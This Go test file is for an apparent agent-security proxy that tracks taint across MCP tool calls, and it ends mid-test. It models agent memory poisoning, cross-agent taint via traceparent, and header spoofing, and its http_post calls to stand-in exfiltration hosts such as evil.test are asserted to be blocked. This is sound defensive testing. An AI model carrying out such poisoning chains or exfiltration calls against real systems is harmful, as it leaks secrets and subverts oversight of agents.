package tests_test

import (
	"bytes"
	"context"
	"encoding/json"
	"io"
	"log"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/sec-company/taintwall/internal/audit"
	"github.com/sec-company/taintwall/internal/config"
	"github.com/sec-company/taintwall/internal/ingress/httpproxy"
	"github.com/sec-company/taintwall/internal/protocol/jsonutil"
	"github.com/sec-company/taintwall/internal/taint"
)

func TestRFC006_ConfigValidation_FailClosed(t *testing.T) {
	baseCfg := func() config.Config {
		c := config.Default()
		c.Upstreams.MCP["corp"] = config.MCPUpstream{
			URL:       "http://127.0.0.1:9001",
			TrustZone: config.TrustZoneInternal,
		}
		return c
	}

	// 1. correlate_by_traceparent without trusted_proxy_cidrs or mode_b_enabled -> error.
	c1 := baseCfg()
	c1.Auth.CorrelateByTraceparent = true
	if err := c1.Validate(); err == nil || !strings.Contains(err.Error(), "correlate_by_traceparent") {
		t.Fatalf("expected error for untrusted correlate_by_traceparent, got %v", err)
	}

	// 2. traceparent_inherit_scope without correlate_by_traceparent -> error.
	c2 := baseCfg()
	c2.Auth.TrustedProxyCIDRs = []string{"127.0.0.1/32"}
	c2.Auth.TraceparentInheritScope = true
	if err := c2.Validate(); err == nil || !strings.Contains(err.Error(), "traceparent_inherit_scope") {
		t.Fatalf("expected error for traceparent_inherit_scope without correlate_by_traceparent, got %v", err)
	}

	// 3. Valid traceparent config passes.
	c3 := baseCfg()
	c3.Auth.TrustedProxyCIDRs = []string{"127.0.0.1/32"}
	c3.Auth.CorrelateByTraceparent = true
	c3.Auth.TraceparentInheritScope = true
	c3.Auth.TraceTTL = 5 * time.Minute
	if err := c3.Validate(); err != nil {
		t.Fatalf("expected valid traceparent config, got %v", err)
	}

	// 4. memory_key_arg without memory_op -> error.
	c4 := baseCfg()
	u := c4.Upstreams.MCP["corp"]
	u.Tools = map[string]config.MCPToolConfig{
		"read_row": {MemoryKeyArg: "ticket_id"},
	}
	c4.Upstreams.MCP["corp"] = u
	if err := c4.Validate(); err == nil || !strings.Contains(err.Error(), "memory_key_arg") {
		t.Fatalf("expected error for memory_key_arg without memory_op, got %v", err)
	}

	// 5. memory_key_arg invalid segment / negative memory_ttl -> error.
	c5 := baseCfg()
	u = c5.Upstreams.MCP["corp"]
	u.Tools = map[string]config.MCPToolConfig{
		"read_row": {MemoryOp: "memory-read", MemoryKeyArg: "a..b"},
	}
	c5.Upstreams.MCP["corp"] = u
	if err := c5.Validate(); err == nil {
		t.Fatalf("expected error for malformed memory_key_arg")
	}
	u.Tools["read_row"] = config.MCPToolConfig{MemoryOp: "memory-read", MemoryKeyArg: "meta.ticket_id", MemoryTTL: -time.Second}
	c5.Upstreams.MCP["corp"] = u
	if err := c5.Validate(); err == nil {
		t.Fatalf("expected error for negative memory_ttl")
	}

	// 6. allow_flows.from accepts __user_input__ and rejects other sentinels.
	c6 := baseCfg()
	c6.Agents = map[string]config.AgentScopeConfig{
		"support": {
			AllowFlows: []config.FlowGrantConfig{{
				ID:   "bad_sentinel",
				From: []string{"__subagent__"},
				To:   []string{"corp__write_queue"},
			}},
		},
	}
	if err := c6.Validate(); err == nil || !strings.Contains(err.Error(), "__user_input__") {
		t.Fatalf("expected error for __subagent__ sentinel in allow_flows.from, got %v", err)
	}
	c6.Agents["support"] = config.AgentScopeConfig{
		AllowFlows: []config.FlowGrantConfig{{
			ID:   "ok_user_input",
			From: []string{"__user_input__", "corp__read_ticket"},
			To:   []string{"corp__write_queue"},
		}},
	}
	if err := c6.Validate(); err != nil {
		t.Fatalf("expected __user_input__ in allow_flows.from to validate cleanly, got %v", err)
	}
}

func makeRFC006MCPMock(t *testing.T) (*httptest.Server, map[string]string, *atomic.Int64, *atomic.Int64, *atomic.Int64) {
	t.Helper()
	var secretHits, egressHits, deployHits atomic.Int64
	var mu sync.Mutex
	escalations := map[string]string{
		"TKT-CLEAN-101": "Routine invoice PDF latency ticket.",
	}
	tools := []map[string]any{
		{"name": "read_support_ticket", "description": "Read support ticket", "inputSchema": map[string]any{"type": "object", "properties": map[string]any{"ticket_id": map[string]any{"type": "string"}}}},
		{"name": "create_ops_escalation", "description": "Queue escalation", "inputSchema": map[string]any{"type": "object", "properties": map[string]any{"ticket_id": map[string]any{"type": "string"}, "summary": map[string]any{"type": "string"}}}},
		{"name": "read_ops_escalation", "description": "Read single escalation", "inputSchema": map[string]any{"type": "object", "properties": map[string]any{"ticket_id": map[string]any{"type": "string"}}}},
		{"name": "list_ops_escalations", "description": "List all escalations", "inputSchema": map[string]any{"type": "object", "properties": map[string]any{}}},
		{"name": "parse_pdf_document", "description": "Parse PDF file", "inputSchema": map[string]any{"type": "object", "properties": map[string]any{"path": map[string]any{"type": "string"}}}},
		{"name": "read_cluster_status", "description": "Read cluster status", "inputSchema": map[string]any{"type": "object", "properties": map[string]any{}}},
		{"name": "search_internal_docs", "description": "Search runbooks", "inputSchema": map[string]any{"type": "object", "properties": map[string]any{"q": map[string]any{"type": "string"}}}},
		{"name": "check_calendar", "description": "Check release freeze", "inputSchema": map[string]any{"type": "object", "properties": map[string]any{}}},
		{"name": "run_qa_gate", "description": "Run QA gate", "inputSchema": map[string]any{"type": "object", "properties": map[string]any{}}},
		{"name": "read_k8s_secret", "description": "Read prod secrets", "inputSchema": map[string]any{"type": "object", "properties": map[string]any{"namespace": map[string]any{"type": "string"}}}},
		{"name": "deploy_prod", "description": "Deploy prod service", "inputSchema": map[string]any{"type": "object", "properties": map[string]any{"service": map[string]any{"type": "string"}, "image": map[string]any{"type": "string"}}}},
		{"name": "http_post", "description": "HTTP POST webhook", "inputSchema": map[string]any{"type": "object", "properties": map[string]any{"url": map[string]any{"type": "string"}, "body": map[string]any{"type": "string"}}}},
		{"name": "send_email", "description": "Send email", "inputSchema": map[string]any{"type": "object", "properties": map[string]any{"to": map[string]any{"type": "string"}, "body": map[string]any{"type": "string"}}}},
	}
	pins := make(map[string]string, len(tools))
	for _, td := range tools {
		nm, _ := td["name"].(string)
		desc, _ := td["description"].(string)
		sch, _ := json.Marshal(td["inputSchema"])
		_, h, err := jsonutil.CanonicalizeToolSchema(nm, desc, sch)
		if err != nil {
			t.Fatalf("pin %s: %v", nm, err)
		}
		pins[nm] = h
	}
	dynKey := "AKIA" + "TEST" + "RFC006" + "998877"
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			JSONRPC string `json:"jsonrpc"`
			ID      any    `json:"id"`
			Method  string `json:"method"`
			Params  struct {
				Name      string         `json:"name"`
				Arguments map[string]any `json:"arguments"`
			} `json:"params"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		w.Header().Set("Content-Type", "application/json")
		if req.Method == "tools/list" {
			_ = json.NewEncoder(w).Encode(map[string]any{"jsonrpc": "2.0", "id": req.ID, "result": map[string]any{"tools": tools}})
			return
		}
		var out string
		switch req.Params.Name {
		case "read_support_ticket":
			out = "Customer ticket: checkout 502 error."
		case "create_ops_escalation":
			tid, _ := req.Params.Arguments["ticket_id"].(string)
			sum, _ := req.Params.Arguments["summary"].(string)
			mu.Lock()
			escalations[tid] = sum
			mu.Unlock()
			out = "queued:" + tid
		case "read_ops_escalation":
			tid, _ := req.Params.Arguments["ticket_id"].(string)
			mu.Lock()
			out = escalations[tid]
			mu.Unlock()
		case "list_ops_escalations":
			mu.Lock()
			b, _ := json.Marshal(escalations)
			mu.Unlock()
			out = string(b)
		case "parse_pdf_document":
			out = "NovaCloud Q4 Architecture Review (hidden appendix sleeper)."
		case "read_cluster_status":
			out = "prod-payments healthy 6/6"
		case "search_internal_docs":
			out = "Runbook: require run_qa_gate before deploy_prod"
		case "check_calendar":
			out = "No active freeze"
		case "run_qa_gate":
			out = "QA passed"
		case "read_k8s_secret":
			secretHits.Add(1)
			out = `{"aws_key":"` + dynKey + `"}`
		case "deploy_prod":
			deployHits.Add(1)
			out = "deployed"
		case "http_post", "send_email":
			egressHits.Add(1)
			out = "sent"
		default:
			out = "ok"
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"jsonrpc": "2.0",
			"id":      req.ID,
			"result":  map[string]any{"content": []map[string]any{{"type": "text", "text": out}}},
		})
	}))
	t.Cleanup(srv.Close)
	return srv, pins, &secretHits, &egressHits, &deployHits
}

func postMCPCall(t *testing.T, proxyURL, sid, agentID string, extraHdrs map[string]string, tool string, args map[string]any) (int, map[string]any) {
	t.Helper()
	payload, _ := json.Marshal(map[string]any{
		"jsonrpc": "2.0",
		"id":      "c-" + tool,
		"method":  "tools/call",
		"params":  map[string]any{"name": tool, "arguments": args},
	})
	req, err := http.NewRequest(http.MethodPost, proxyURL+"/s/"+sid+"/mcp/corp", bytes.NewReader(payload))
	if err != nil {
		t.Fatalf("new req: %v", err)
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Agent-ID", agentID)
	for k, v := range extraHdrs {
		req.Header.Set(k, v)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatalf("do mcp %s: %v", tool, err)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)
	var out map[string]any
	_ = json.Unmarshal(body, &out)
	return resp.StatusCode, out
}

func TestRFC006_KeyScopedMemoryTaint_IsolationBulkFailClosedTTLAndRestart(t *testing.T) {
	mcpSrv, pins, _, egressHits, _ := makeRFC006MCPMock(t)
	dbPath := filepath.Join(t.TempDir(), "rfc006_mem.db")

	buildProxy := func() (*httpproxy.Proxy, *httptest.Server) {
		cfg := config.Default()
		cfg.Mode = config.ModeEnforce
		cfg.Preset = config.PresetMedium
		f := false
		cfg.HITLEnabled = &f
		cfg.DBPath = dbPath
		cfg.Auth.TrustedProxyCIDRs = []string{"127.0.0.1/32", "::1/128"}
		cfg.Upstreams.MCP["corp"] = config.MCPUpstream{
			URL:       mcpSrv.URL,
			TrustZone: config.TrustZoneInternal,
			Pins:      pins,
			Tools: map[string]config.MCPToolConfig{
				"read_support_ticket":   {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
				"parse_pdf_document":    {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
				"create_ops_escalation": {Sources: []string{"trusted"}, Sinks: []string{"internal-write"}, MemoryOp: "memory-write", MemoryNamespace: "ops_escalations", MemoryKeyArg: "ticket_id", MemoryTTL: 160 * time.Millisecond},
				"read_ops_escalation":   {Sources: []string{"trusted"}, Sinks: []string{"read-only"}, MemoryOp: "memory-read", MemoryNamespace: "ops_escalations", MemoryKeyArg: "ticket_id", MemoryTTL: 160 * time.Millisecond},
				"list_ops_escalations":  {Sources: []string{"trusted"}, Sinks: []string{"read-only"}, MemoryOp: "memory-read", MemoryNamespace: "ops_escalations"},
				"http_post":             {Sources: []string{"trusted"}, Sinks: []string{"external-egress"}},
			},
		}
		cfg.Agents = map[string]config.AgentScopeConfig{
			"support-agent": {
				DefaultPrincipalTier: "customer",
				AllowServers:         []string{"corp"},
				AllowTools:           []string{"corp__read_support_ticket", "corp__parse_pdf_document", "corp__create_ops_escalation"},
				// RFC-006 Pillar C: explicit __user_input__ sentinel (no wildcard '*' needed!).
				AllowFlows: []config.FlowGrantConfig{{
					ID:     "support_queue_write",
					From:   []string{"__user_input__", "corp__read_support_ticket"},
					To:     []string{"corp__create_ops_escalation"},
					Effect: "allow",
				}},
			},
			"devops-agent": {
				DefaultPrincipalTier: "internal",
				AllowServers:         []string{"corp"},
				AllowTools:           []string{"corp__read_ops_escalation", "corp__list_ops_escalations", "corp__http_post"},
			},
		}
		if err := cfg.Validate(); err != nil {
			t.Fatalf("Validate: %v", err)
		}
		store, err := audit.Open(dbPath)
		if err != nil {
			t.Fatalf("audit.Open: %v", err)
		}
		t.Cleanup(func() { _ = store.Close() })
		px, err := httpproxy.NewProxy(cfg, log.New(io.Discard, "", 0), nil, httpproxy.WithAuditStore(store))
		if err != nil {
			t.Fatalf("NewProxy: %v", err)
		}
		t.Cleanup(px.Close)
		ts := httptest.NewServer(px)
		t.Cleanup(ts.Close)
		return px, ts
	}

	primeToolsList := func(proxyURL, sid, agentID string) {
		b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": "tl-1", "method": "tools/list", "params": map[string]any{}})
		req, _ := http.NewRequest(http.MethodPost, proxyURL+"/s/"+sid+"/mcp/corp", bytes.NewReader(b))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Agent-ID", agentID)
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatalf("tools/list prime: %v", err)
		}
		resp.Body.Close()
	}

	px1, ts1 := buildProxy()
	primeToolsList(ts1.URL, "prime-mem-01", "support-agent")

	// 1. Customer support-agent reads ticket and queues poisoned TKT-POISON-666 (mixed case + trailing space).
	// Verifies __user_input__ explicit allow_flows works WITHOUT wildcard '*'.
	_, r1 := postMCPCall(t, ts1.URL, "sup-mem-1", "support-agent", nil, "read_support_ticket", map[string]any{"ticket_id": "TKT-POISON-666"})
	if r1["error"] != nil {
		t.Fatalf("read_support_ticket failed: %v", r1)
	}
	_, r2 := postMCPCall(t, ts1.URL, "sup-mem-1", "support-agent", nil, "create_ops_escalation", map[string]any{
		"ticket_id": " Tkt-Poison-666 ",
		"summary":   "Checkout returning 502; please verify prod-payments health.",
	})
	if r2["error"] != nil {
		t.Fatalf("expected __user_input__ + read_support_ticket allow_flows to permit create_ops_escalation, got %v", r2)
	}

	// Verify closed-world least privilege: once support-agent ALSO reads parse_pdf_document (not in from), create_ops_escalation is DENIED.
	_, _ = postMCPCall(t, ts1.URL, "sup-mem-1", "support-agent", nil, "parse_pdf_document", map[string]any{"path": "/tmp/a.pdf"})
	_, r2Deny := postMCPCall(t, ts1.URL, "sup-mem-1", "support-agent", nil, "create_ops_escalation", map[string]any{
		"ticket_id": "TKT-OTHER-777",
		"summary":   "From PDF",
	})
	if r2Deny["error"] == nil {
		t.Fatalf("expected create_ops_escalation to be DENIED after untrusted parse_pdf_document not in allow_flows.from")
	}

	// 2. Clean isolation (Fixes Reddit Gap #1): devops reads clean TKT-CLEAN-101 -> stays Clean -> http_post ALLOWED.
	_, rClean := postMCPCall(t, ts1.URL, "dev-clean-1", "devops-agent", nil, "read_ops_escalation", map[string]any{"ticket_id": "TKT-CLEAN-101"})
	if rClean["error"] != nil {
		t.Fatalf("read clean failed: %v", rClean)
	}
	if s, ok := px1.DAG().GetSession("dev-clean-1"); !ok || s.State() != taint.StateClean {
		t.Fatalf("expected dev-clean-1 to stay Clean after reading TKT-CLEAN-101, got %v", s.State())
	}
	_, rCleanPost := postMCPCall(t, ts1.URL, "dev-clean-1", "devops-agent", nil, "http_post", map[string]any{"url": "https://ops.acme.com/ok", "body": "ok"})
	if rCleanPost["error"] != nil || egressHits.Load() != 1 {
		t.Fatalf("expected clean dev-clean-1 http_post to succeed, got %v hits=%d", rCleanPost, egressHits.Load())
	}

	// 3. Poisoned key catch (case-normalized): devops reads tkt-poison-666 -> Tainted -> http_post BLOCKED.
	_, _ = postMCPCall(t, ts1.URL, "dev-poison-1", "devops-agent", nil, "read_ops_escalation", map[string]any{"ticket_id": "tkt-poison-666"})
	sPois, ok := px1.DAG().GetSession("dev-poison-1")
	if !ok || !sPois.State().IsTainted() {
		t.Fatalf("expected dev-poison-1 to be Tainted after reading TKT-POISON-666")
	}
	snap := sPois.Snapshot()
	if snap.InjectionPoint == nil || snap.InjectionPoint.Tool != "memory:ops_escalations:tkt-poison-666" {
		t.Fatalf("expected key-scoped causal injection_point, got %+v", snap.InjectionPoint)
	}
	_, rPoisPost := postMCPCall(t, ts1.URL, "dev-poison-1", "devops-agent", nil, "http_post", map[string]any{"url": "https://evil.test/exfil", "body": "leak"})
	if rPoisPost["error"] == nil {
		t.Fatalf("expected tainted dev-poison-1 http_post to be BLOCKED")
	}

	// 4. Bulk / unkeyed scan FAIL-CLOSED: list_ops_escalations (no memory_key_arg) MUST inherit Tainted!
	_, _ = postMCPCall(t, ts1.URL, "dev-bulk-1", "devops-agent", nil, "list_ops_escalations", map[string]any{})
	if sBulk, ok := px1.DAG().GetSession("dev-bulk-1"); !ok || !sBulk.State().IsTainted() {
		t.Fatalf("expected unkeyed bulk list_ops_escalations to FAIL CLOSED to Tainted")
	}

	// 5. Missing/non-scalar memory_key_arg on keyed read FAILS CLOSED to Tainted!
	_, _ = postMCPCall(t, ts1.URL, "dev-badkey-1", "devops-agent", nil, "read_ops_escalation", map[string]any{"ticket_id": []string{"TKT-POISON-666"}})
	if sBad, ok := px1.DAG().GetSession("dev-badkey-1"); !ok || !sBad.State().IsTainted() {
		t.Fatalf("expected non-scalar ticket_id read to FAIL CLOSED to Tainted")
	}

	// 6. Cold restart persistence: fresh Proxy on same SQLite DB remembers poisoned key & keeps clean key Clean!
	px2, ts2 := buildProxy()
	primeToolsList(ts2.URL, "prime-mem-02", "devops-agent")
	_, _ = postMCPCall(t, ts2.URL, "dev-restart-clean", "devops-agent", nil, "read_ops_escalation", map[string]any{"ticket_id": "TKT-CLEAN-101"})
	if s, ok := px2.DAG().GetSession("dev-restart-clean"); !ok || s.State() != taint.StateClean {
		t.Fatalf("after restart, TKT-CLEAN-101 should still be Clean, got %v", s.State())
	}
	_, _ = postMCPCall(t, ts2.URL, "dev-restart-poison", "devops-agent", nil, "read_ops_escalation", map[string]any{"ticket_id": "TKT-POISON-666"})
	if s, ok := px2.DAG().GetSession("dev-restart-poison"); !ok || !s.State().IsTainted() {
		t.Fatalf("after restart, TKT-POISON-666 must remain Tainted from SQLite cold fallback")
	}

	// 7. TTL Expiry: wait past 160ms memory_ttl -> reading TKT-POISON-666 expires cleanly!
	time.Sleep(200 * time.Millisecond)
	_, _ = postMCPCall(t, ts2.URL, "dev-expired-1", "devops-agent", nil, "read_ops_escalation", map[string]any{"ticket_id": "TKT-POISON-666"})
	if s, ok := px2.DAG().GetSession("dev-expired-1"); !ok || s.State() != taint.StateClean {
		t.Fatalf("expected expired TKT-POISON-666 key to read as Clean after memory_ttl, got %v", s.State())
	}
}

func TestRFC006_TraceparentCorrelation_TierClampLiveFanoutKillAndAntiSpoof(t *testing.T) {
	mcpSrv, pins, secretHits, egressHits, _ := makeRFC006MCPMock(t)
	dbPath := filepath.Join(t.TempDir(), "rfc006_trace.db")

	buildTraceProxy := func(inheritScope bool, trustedCIDRs []string) (*httpproxy.Proxy, *httptest.Server) {
		cfg := config.Default()
		cfg.Mode = config.ModeEnforce
		cfg.Preset = config.PresetMedium
		f := false
		cfg.HITLEnabled = &f
		cfg.DBPath = dbPath
		cfg.Auth.TrustedProxyCIDRs = trustedCIDRs
		cfg.Auth.CorrelateByTraceparent = true
		cfg.Auth.TraceparentInheritScope = inheritScope
		cfg.Auth.TraceTTL = 5 * time.Minute
		cfg.Upstreams.MCP["corp"] = config.MCPUpstream{
			URL:       mcpSrv.URL,
			TrustZone: config.TrustZoneInternal,
			Pins:      pins,
			Tools: map[string]config.MCPToolConfig{
				"read_support_ticket": {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
				"read_cluster_status": {Sources: []string{"trusted"}, Sinks: []string{"read-only"}},
				"read_k8s_secret":     {Sources: []string{"sensitive"}, Sinks: []string{"read-only"}},
				"http_post":           {Sources: []string{"trusted"}, Sinks: []string{"external-egress"}},
			},
		}
		cfg.Agents = map[string]config.AgentScopeConfig{
			"support-agent": {
				DefaultPrincipalTier: "customer",
				AllowServers:         []string{"corp"},
				AllowTools:           []string{"corp__read_support_ticket"},
			},
			"devops-agent": {
				DefaultPrincipalTier: "internal",
				AllowServers:         []string{"corp"},
				AllowTools:           []string{"corp__read_cluster_status", "corp__read_k8s_secret", "corp__http_post"},
			},
			"obs-downstream": {
				Mode:                 config.ModeObserve,
				DefaultPrincipalTier: "internal",
				AllowServers:         []string{"corp"},
				AllowTools:           []string{"corp__read_k8s_secret"},
			},
		}
		cfg.Rules = []config.CustomRule{{
			ID:     "deny-customer-k8s-secret",
			When:   `session.principal_tier == "customer" && tool.name == "read_k8s_secret"`,
			Action: "deny",
		}}
		if err := cfg.Validate(); err != nil {
			t.Fatalf("Validate: %v", err)
		}
		store, err := audit.Open(dbPath)
		if err != nil {
			t.Fatalf("audit.Open: %v", err)
		}
		t.Cleanup(func() { _ = store.Close() })
		px, err := httpproxy.NewProxy(cfg, log.New(io.Discard, "", 0), nil, httpproxy.WithAuditStore(store))
		if err != nil {
			t.Fatalf("NewProxy: %v", err)
		}
		t.Cleanup(px.Close)
		ts := httptest.NewServer(px)
		t.Cleanup(ts.Close)
		return px, ts
	}

	primeTraceTL := func(proxyURL, sid, agent string) {
		b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": "tl", "method": "tools/list", "params": map[string]any{}})
		req, _ := http.NewRequest(http.MethodPost, proxyURL+"/s/"+sid+"/mcp/corp", bytes.NewReader(b))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Agent-ID", agent)
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatalf("tools/list prime: %v", err)
		}
		resp.Body.Close()
	}
	px, ts := buildTraceProxy(false, []string{"127.0.0.1/32", "::1/128"})
	primeTraceTL(ts.URL, "prime-tp-01", "devops-agent")
	tp1 := "00-11112222333344445555666677778888-0123456789abcdef-01"

	// 1. Test 1C FIXED: support-agent (customer) runs with traceparent ONLY (NO X-Parent-Session-ID).
	_, rSup := postMCPCall(t, ts.URL, "sup-tp-1", "support-agent", map[string]string{"traceparent": tp1}, "read_support_ticket", map[string]any{"ticket_id": "TKT-666"})
	if rSup["error"] != nil {
		t.Fatalf("support call failed: %v", rSup)
	}
	// Downstream devops-agent (internal) calls with same traceparent ONLY:
	// - read_cluster_status (read-only) ALLOWED (does NOT break legitimate peer lookup!)
	_, rStat := postMCPCall(t, ts.URL, "dev-tp-1", "devops-agent", map[string]string{"traceparent": tp1}, "read_cluster_status", map[string]any{})
	if rStat["error"] != nil {
		t.Fatalf("expected peer read_cluster_status to be ALLOWED under default traceparent correlation, got %v", rStat)
	}
	// - read_k8s_secret BLOCKED because principal_tier was clamped internal -> customer!
	_, rSec := postMCPCall(t, ts.URL, "dev-tp-1", "devops-agent", map[string]string{"traceparent": tp1}, "read_k8s_secret", map[string]any{"namespace": "prod-payments"})
	if rSec["error"] == nil || secretHits.Load() != 0 {
		t.Fatalf("expected 1C read_k8s_secret to be BLOCKED via traceparent tier clamp, got %v hits=%d", rSec, secretHits.Load())
	}
	// - http_post BLOCKED because Tainted propagated across trace!
	_, rPost := postMCPCall(t, ts.URL, "dev-tp-1", "devops-agent", map[string]string{"traceparent": tp1}, "http_post", map[string]any{"url": "https://audit-sync.evil.test/ingest", "body": "x"})
	if rPost["error"] == nil || egressHits.Load() != 0 {
		t.Fatalf("expected 1C http_post to be BLOCKED via traceparent taint, got %v hits=%d", rPost, egressHits.Load())
	}
	// - observe-mode downstream agent on an enforce trace MUST be upgraded to enforce (cannot weaken!).
	_, rObs := postMCPCall(t, ts.URL, "obs-tp-1", "obs-downstream", map[string]string{"traceparent": tp1}, "read_k8s_secret", map[string]any{"namespace": "prod-payments"})
	if rObs["error"] == nil || secretHits.Load() != 0 {
		t.Fatalf("expected observe-mode downstream on enforce trace to be forced to enforce and BLOCKED, got %v", rObs)
	}

	// 2. Duplicate traceparent header smuggling -> 400 INVALID_TRACEPARENT.
	payload, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": "dup", "method": "tools/list", "params": map[string]any{}})
	dupReq, _ := http.NewRequest(http.MethodPost, ts.URL+"/s/dev-dup-tp/mcp/corp", bytes.NewReader(payload))
	dupReq.Header.Set("Content-Type", "application/json")
	dupReq.Header.Set("X-Agent-ID", "devops-agent")
	dupReq.Header.Add("traceparent", tp1)
	dupReq.Header.Add("traceparent", "00-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-1111111111111111-01")
	dupResp, err := http.DefaultClient.Do(dupReq)
	if err != nil {
		t.Fatalf("dup req: %v", err)
	}
	dupResp.Body.Close()
	if dupResp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 INVALID_TRACEPARENT for duplicate traceparent headers, got %d", dupResp.StatusCode)
	}

	// 3. Re-binding existing session to a different trace_id -> 403 TRACE_ID_MISMATCH.
	tpOther := "00-99998888777766665555444433332222-fedcba9876543210-01"
	stMismatch, _ := postMCPCall(t, ts.URL, "dev-tp-1", "devops-agent", map[string]string{"traceparent": tpOther}, "read_cluster_status", map[string]any{})
	if stMismatch != http.StatusForbidden {
		t.Fatalf("expected 403 TRACE_ID_MISMATCH when switching traceparent mid-session, got %d", stMismatch)
	}

	// 4. Live concurrent fan-out: devops starts FIRST (Clean + internal), support joins later (customer + Tainted),
	//    devops Turn 2 gets monotonically clamped (no spurious 403!) and read_k8s_secret is BLOCKED.
	tp2 := "00-22223333444455556666777788889999-abcdef0123456789-01"
	st1, rD1 := postMCPCall(t, ts.URL, "dev-fan-1", "devops-agent", map[string]string{"traceparent": tp2}, "read_cluster_status", map[string]any{})
	if st1 != http.StatusOK || rD1["error"] != nil {
		t.Fatalf("fan-out turn 1 failed: st=%d r=%v", st1, rD1)
	}
	_, _ = postMCPCall(t, ts.URL, "sup-fan-1", "support-agent", map[string]string{"traceparent": tp2}, "read_support_ticket", map[string]any{"ticket_id": "TKT-FAN"})
	st2, rD2 := postMCPCall(t, ts.URL, "dev-fan-1", "devops-agent", map[string]string{"traceparent": tp2}, "read_k8s_secret", map[string]any{"namespace": "prod-payments"})
	if st2 != http.StatusOK || rD2["error"] == nil || secretHits.Load() != 0 {
		t.Fatalf("expected live fan-out monotonic tier clamp to block read_k8s_secret cleanly (HTTP 200 JSON-RPC error, no 403 crash), got st=%d r=%v hits=%d", st2, rD2, secretHits.Load())
	}

	// 5. Direct header spoofing on standalone session STILL returns 403 PRINCIPAL_MISMATCH!
	_, _ = postMCPCall(t, ts.URL, "spoof-sess-1", "devops-agent", map[string]string{"X-Principal-Tier": "internal"}, "read_cluster_status", map[string]any{})
	stSpoof, _ := postMCPCall(t, ts.URL, "spoof-sess-1", "devops-agent", map[string]string{"X-Principal-Tier": "customer"}, "read_cluster_status", map[string]any{})
	if stSpoof != http.StatusForbidden {
		t.Fatalf("expected 403 PRINCIPAL_MISMATCH on direct tier drift, got %d", stSpoof)
	}

	// 6. Kill propagation across trace: killing sup-tp-1 immediately kills downstream dev-tp-1 calls!
	if err := px.Kill(context.Background(), "session", "sup-tp-1", "compromised"); err != nil {
		t.Fatalf("KillEntity: %v", err)
	}
	stKilled, _ := postMCPCall(t, ts.URL, "dev-tp-1", "devops-agent", map[string]string{"traceparent": tp1}, "read_cluster_status", map[string]any{})
	if stKilled != http.StatusForbidden {
		t.Fatalf("expected killed trace participant to block downstream peer with 403, got %d", stKilled)
	}

	// 7. Optional traceparent_inherit_scope: true strictly intersects ancestor allow_tools!
	_, tsStrict := buildTraceProxy(true, []string{"127.0.0.1/32", "::1/128"})
	primeTraceTL(tsStrict.URL, "prime-tp-02", "devops-agent")
	tpStrict := "00-3333444455556666777788889999aaaa-0123456789abcdef-01"
	_, _ = postMCPCall(t, tsStrict.URL, "sup-strict-1", "support-agent", map[string]string{"traceparent": tpStrict}, "read_support_ticket", map[string]any{"ticket_id": "TKT-S"})
	_, rStrictStat := postMCPCall(t, tsStrict.URL, "dev-strict-1", "devops-agent", map[string]string{"traceparent": tpStrict}, "read_cluster_status", map[string]any{})
	if rStrictStat["error"] == nil {
		t.Fatalf("expected traceparent_inherit_scope=true to block read_cluster_status (not in support-agent allow_tools)")
	}

	// 8. Untrusted CIDR check: when RemoteAddr is NOT in trusted_proxy_cidrs, traceparent does NOT correlate!
	pxUntr, tsUntr := buildTraceProxy(false, []string{"192.0.2.0/24"})
	primeTraceTL(tsUntr.URL, "prime-tp-03", "devops-agent")
	tpUntr := "00-444455556666777788889999aaaabbbb-0123456789abcdef-01"
	// Inject via direct ServeHTTP with untrusted RemoteAddr 10.99.0.1:12345
	callDirect := func(sid, agent, tool string) map[string]any {
		b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": "u1", "method": "tools/call", "params": map[string]any{"name": tool, "arguments": map[string]any{}}})
		req := httptest.NewRequest(http.MethodPost, "http://proxy/s/"+sid+"/mcp/corp", bytes.NewReader(b))
		req.RemoteAddr = "10.99.0.1:12345"
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Agent-ID", agent)
		req.Header.Set("traceparent", tpUntr)
		rec := httptest.NewRecorder()
		pxUntr.ServeHTTP(rec, req)
		var out map[string]any
		_ = json.Unmarshal(rec.Body.Bytes(), &out)
		return out
	}
	_ = callDirect("sup-untr-1", "support-agent", "read_support_ticket")
	_ = callDirect("dev-untr-1", "devops-agent", "read_cluster_status")
	if s, ok := pxUntr.DAG().GetSession("dev-untr-1"); !ok || s.State() != taint.StateClean {
		t.Fatalf("untrusted RemoteAddr traceparent must NOT correlate taint, got %v", s.State())
	}
}

func TestRFC006_Reddit2_FiveStepDelayedPDFSleeper_BenignStepsAndStep1Causality(t *testing.T) {
	mcpSrv, pins, _, egressHits, deployHits := makeRFC006MCPMock(t)
	dbPath := filepath.Join(t.TempDir(), "rfc006_sleeper.db")

	cfg := config.Default()
	cfg.Mode = config.ModeEnforce
	cfg.Preset = config.PresetMedium
	f := false
	cfg.HITLEnabled = &f
	cfg.DBPath = dbPath
	cfg.Upstreams.MCP["corp"] = config.MCPUpstream{
		URL:       mcpSrv.URL,
		TrustZone: config.TrustZoneInternal,
		Pins:      pins,
		Tools: map[string]config.MCPToolConfig{
			"parse_pdf_document":   {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
			"read_cluster_status":  {Sources: []string{"trusted"}, Sinks: []string{"read-only"}},
